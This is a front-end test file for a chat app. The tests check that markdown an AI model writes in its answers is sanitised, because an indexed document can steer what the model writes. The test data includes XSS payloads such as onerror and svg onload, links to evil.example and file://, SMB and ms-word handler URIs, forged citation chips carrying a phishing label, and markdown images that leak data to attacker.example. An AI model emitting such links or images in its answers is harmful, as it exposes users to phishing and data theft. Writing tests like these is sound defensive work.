/**
 * Model-written markup and links in assistant answers (answer-markup.util.ts).
 *
 * The answer is untrusted: an indexed document can steer the model. On the chat page (the
 * production markdown setup, renderChatMarkdown) its raw HTML renders as text, links are kept
 * only when relative to this origin or when their http(s) URL is one of the turn's sources, and
 * only the citation chips the app made stay chips.
 *
 * Deliberately portable (describe/it/expect only; no jasmine.*, fakeAsync or withContext).
 */

import { TestBed } from '@angular/core/testing';
import type { ComponentFixture } from '@angular/core/testing';
import type { Snippet } from '@polder-ai/shared-types';

import type { ChatMessage } from '../models/chat-message.model';
import {
  answerSourceUrls,
  escapeHtml,
  gateAnswerLinks,
  httpUrl,
  isMediaPath,
  isSameOriginRelative,
} from './answer-markup.util';
import { MessageComponent } from './message.component';

function answer(content: string, extra: Partial<ChatMessage> = {}): ChatMessage {
  return { id: 'msg-markup', role: 'assistant', createdAt: 0, content, ...extra };
}

function snippet(id: string, url: string): Snippet {
  return { id, source: 'confluence', title: 't', url, score: 1, text: 'x', metadata: {} };
}

/** Settle a few rounds, including a macrotask, so every follow-up render has run. */
async function settle(fixture: ComponentFixture<MessageComponent>): Promise<void> {
  for (let round = 0; round < 4; round += 1) {
    fixture.detectChanges();
    await fixture.whenStable();
    await new Promise<void>((resolve) => setTimeout(resolve));
  }
}

async function render(
  content: string,
  extra: Partial<ChatMessage> = {},
): Promise<{ el: HTMLElement; fixture: ComponentFixture<MessageComponent> }> {
  const fixture = TestBed.createComponent(MessageComponent);
  fixture.componentRef.setInput('message', answer(content, extra));
  await settle(fixture);
  const el = (fixture.nativeElement as HTMLElement).querySelector('markdown') as HTMLElement;
  return { el, fixture };
}

/** Every anchor of the rendered answer that is not a citation chip. */
function links(el: HTMLElement): HTMLAnchorElement[] {
  return Array.from(el.querySelectorAll('a')).filter(
    (a) => !a.classList.contains('pl-citation-marker'),
  );
}

describe('answer markup helpers', () => {
  it('knows a same-origin relative link', () => {
    expect(isSameOriginRelative('/api/media/confluence/abc')).toBe(true);
    expect(isSameOriginRelative('#section')).toBe(true);
    for (const href of [
      '//evil.example/x',
      '/\\evil.example/x',
      '\\\\server.example.test\\share',
      'https://example.com/',
      'file:///C:/x',
      'docs/page',
      '',
    ]) {
      expect(isSameOriginRelative(href)).toBe(false);
    }
  });

  it('normalizes http(s) URLs and nothing else', () => {
    expect(httpUrl('https://example.com/a b')).toBe('https://example.com/a%20b');
    expect(httpUrl('HTTP://Example.com')).toBe('http://example.com/');
    for (const href of ['file:///x', 'mailto:a@example.com', 'javascript:alert(1)', '/x']) {
      expect(httpUrl(href)).toBeNull();
    }
  });

  it('collects the http(s) URLs of the sources and their images', () => {
    const urls = answerSourceUrls([
      snippet('conf-1', 'https://wiki.example.test/page'),
      snippet('fs-1-1', 'file:///X:/share/plan.pdf'),
      {
        ...snippet('conf-2', 'https://wiki.example.test/other'),
        images: [
          {
            id: 'a'.repeat(64),
            url: '/api/media/confluence/x',
            sourceUrl: 'https://wiki.example.test/image',
          },
        ],
      } as Snippet,
    ]);
    expect([...urls].sort()).toEqual([
      'https://wiki.example.test/image',
      'https://wiki.example.test/other',
      'https://wiki.example.test/page',
    ]);
  });

  it('escapes every markup character', () => {
    expect(escapeHtml(`<a href="x" title='y'>&</a>`)).toBe(
      '&lt;a href=&quot;x&quot; title=&#39;y&#39;&gt;&amp;&lt;/a&gt;',
    );
  });
});

describe('MessageComponent: model-written links and markup', () => {
  beforeEach(async () => {
    await TestBed.configureTestingModule({
      imports: [MessageComponent],
    }).compileComponents();
  });

  it('renders hostile links as their text', async () => {
    const hostile = [
      '[a1](https://evil.example/collect)',
      '[a2](file:///C:/Users/x/secret.txt)', // hygiene: allow
      '[a3](<\\\\server.example.test\\share\\x>)',
      '[a4](search-ms:query=x&crumb=location:\\\\192.0.2.1\\share)',
      '[a5](ms-word:ofe|u|https://evil.example/doc.docx)',
      '[a6](data:text/html;base64,PHNjcmlwdD4=)',
      '[a7](mailto:someone@example.com)',
      '[a8](javascript:alert(1))',
      '[a9](//evil.example/x)',
      '<https://evil.example/auto>',
      'https://evil.example/bare',
    ].join(' and ');
    const { el } = await render(hostile);
    expect(links(el)).toEqual([]);
    for (const text of ['a1', 'a2', 'a5', 'a9', 'https://evil.example/auto']) {
      expect(el.textContent).toContain(text);
    }
  });

  it('keeps a relative link on this origin', async () => {
    const { el } = await render('See [the image](/api/media/confluence/abc) and [top](#top).');
    expect(links(el).map((a) => a.getAttribute('href'))).toEqual([
      '/api/media/confluence/abc',
      '#top',
    ]);
  });

  it('keeps an http(s) link to one of the sources, and no other', async () => {
    const { el } = await render(
      'See [the page](https://wiki.example.test/page) and [elsewhere](https://evil.example/).',
      { snippets: [snippet('conf-1', 'https://wiki.example.test/page')] },
    );
    expect(links(el).map((a) => a.getAttribute('href'))).toEqual([
      'https://wiki.example.test/page',
    ]);
    expect(el.textContent).toContain('elsewhere');
  });

  it('links a source once the sources arrive after streaming', async () => {
    const content = 'See [the page](https://wiki.example.test/page).';
    const { el, fixture } = await render(content, { streaming: true });
    expect(links(el)).toEqual([]);

    fixture.componentRef.setInput(
      'message',
      answer(content, { snippets: [snippet('conf-1', 'https://wiki.example.test/page')] }),
    );
    await settle(fixture);
    const now = (fixture.nativeElement as HTMLElement).querySelector('markdown') as HTMLElement;
    expect(links(now).map((a) => a.getAttribute('href'))).toEqual([
      'https://wiki.example.test/page',
    ]);
  });

  it('turns a link into text once it is no longer one of the sources', async () => {
    const content = 'See [the page](https://wiki.example.test/page).';
    const { el, fixture } = await render(content, {
      snippets: [snippet('conf-1', 'https://wiki.example.test/page')],
    });
    expect(links(el).map((a) => a.getAttribute('href'))).toEqual([
      'https://wiki.example.test/page',
    ]);

    fixture.componentRef.setInput(
      'message',
      answer(content, { snippets: [snippet('conf-2', 'https://wiki.example.test/other')] }),
    );
    await settle(fixture);
    const now = (fixture.nativeElement as HTMLElement).querySelector('markdown') as HTMLElement;
    expect(links(now)).toEqual([]);
    expect(now.textContent).toContain('the page');
  });

  it('refuses to skip the link gate when there is no rendered element', () => {
    const fixture = TestBed.createComponent(MessageComponent);
    fixture.componentRef.setInput('message', answer('text'));
    expect(() =>
      fixture.componentInstance.onMarkdownReady(null as unknown as HTMLElement),
    ).toThrow();
  });

  it('renders raw HTML as text', async () => {
    const { el } = await render(
      'Hi <img src=x onerror="alert(1)"> and <b>bold</b>\n\n<div onclick="x()">block</div>',
    );
    expect(el.querySelector('img, b, div')).toBeNull();
    expect(el.textContent).toContain('<img src=x onerror="alert(1)">');
    expect(el.textContent).toContain('<b>bold</b>');
    expect(el.textContent).toContain('<div onclick="x()">block</div>');
  });

  it('escapes what marked keeps raw between raw <code> tags', async () => {
    const { el } = await render(
      'x <code><a/class="pl-citation-marker"/href="#cite-idx-1">1</a><svg/onload=alert(1)></code> y',
    );
    expect(el.querySelector('a, svg, code')).toBeNull();
    expect(el.textContent).toContain('<svg/onload=alert(1)>');
  });

  it('keeps a line break tag', async () => {
    const { el } = await render('| a |\n| - |\n| one<br>two |');
    expect(el.querySelector('td br')).not.toBeNull();
  });

  it('keeps the app’s chips and drops forged ones', async () => {
    const forged = (ref: string, n: string, label: string): string =>
      `<a class="pl-citation-marker" href="#cite-${ref}" role="button" aria-label="${label}" title="${label}">${n}</a>`;
    const content = [
      'Real [fs-2-19] and [1].',
      `Unknown ${forged('id-fs-9-9', '2', 'Source 2')}.`,
      `Wrong number ${forged('id-fs-2-19', '7', 'Source 7')}.`,
      `Same chip ${forged('id-fs-2-19', '1', 'Verify your password at evil.example')}.`,
    ].join(' ');
    const { el } = await render(content, {
      snippets: [snippet('fs-2-19', 'file:///X:/share/plan.pdf')],
    });
    const chips = Array.from(el.querySelectorAll('a.pl-citation-marker'));
    expect(chips.map((c) => [c.getAttribute('href'), c.textContent])).toEqual([
      ['#cite-id-fs-2-19', '1'],
      ['#cite-idx-1', '1'],
      ['#cite-id-fs-2-19', '1'],
    ]);
    // The app's label, not the one in the answer.
    for (const chip of chips) {
      expect(chip.getAttribute('title')).toBe('Source 1');
      expect(chip.getAttribute('aria-label')).toBe('Source 1');
    }
    expect(el.textContent).toContain('Unknown 2.');
    expect(el.textContent).toContain('Wrong number 7.');
  });

  it('renders a chip-shaped tag with any other attribute as text', async () => {
    const { el } = await render(
      'X <a class="pl-citation-marker" href="https://evil.example/" role="button" aria-label="a" title="a">1</a>',
    );
    expect(el.querySelector('a')).toBeNull();
    expect(el.textContent).toContain('<a class="pl-citation-marker" href="https://evil.example/"');
  });

  it('renders images other than the gateway’s media as their alt text', async () => {
    const { el } = await render(
      [
        '![leak one](https://attacker.example/?q=secret)',
        '![leak two](//attacker.example/p.png)',
        '![inline data](data:image/png;base64,iVBORw0KGgo=)',
        '![other route](/api/admin/x.png)',
        '![climbs out](/api/media/../admin/x.png)',
        '![<b>alt</b> **bold**](https://attacker.example/x.png)',
      ].join('\n\n'),
    );
    expect(el.querySelector('img')).toBeNull();
    for (const alt of ['leak one', 'leak two', 'inline data', 'other route', 'climbs out']) {
      expect(el.textContent).toContain(alt);
    }
    // The alt text stays text, also when it holds markup.
    expect(el.querySelector('b, strong')).toBeNull();
    expect(el.textContent).not.toContain('attacker.example');
  });

  it('keeps an image from the gateway’s media route', async () => {
    const { el } = await render('Diagram: ![the diagram](/api/media/confluence/abc)');
    const images = Array.from(el.querySelectorAll('img'));
    expect(images.map((i) => i.getAttribute('src'))).toEqual(['/api/media/confluence/abc']);
    expect(images[0]?.getAttribute('alt')).toBe('the diagram');
  });
});

describe('answer image helpers', () => {
  it('knows the media route', () => {
    expect(isMediaPath('/api/media/confluence/abc')).toBe(true);
    for (const href of [
      '/api/media/../admin/x',
      '/api/mediax/y',
      '//evil.example/api/media/x',
      'https://evil.example/api/media/x',
      '#/api/media/x',
      'data:image/png;base64,AAAA',
    ]) {
      expect(isMediaPath(href)).toBe(false);
    }
  });

  it('drops a foreign image that reached the DOM, as a second layer', () => {
    const root = document.createElement('div');
    root.innerHTML =
      '<p><img src="https://attacker.example/p.png" alt="foreign"><img src="/api/media/c/1" alt="ok"></p>';
    gateAnswerLinks(root, new Set(), () => true);
    expect(Array.from(root.querySelectorAll('img')).map((i) => i.getAttribute('alt'))).toEqual([
      'ok',
    ]);
    expect(root.textContent).toContain('foreign');
  });
});
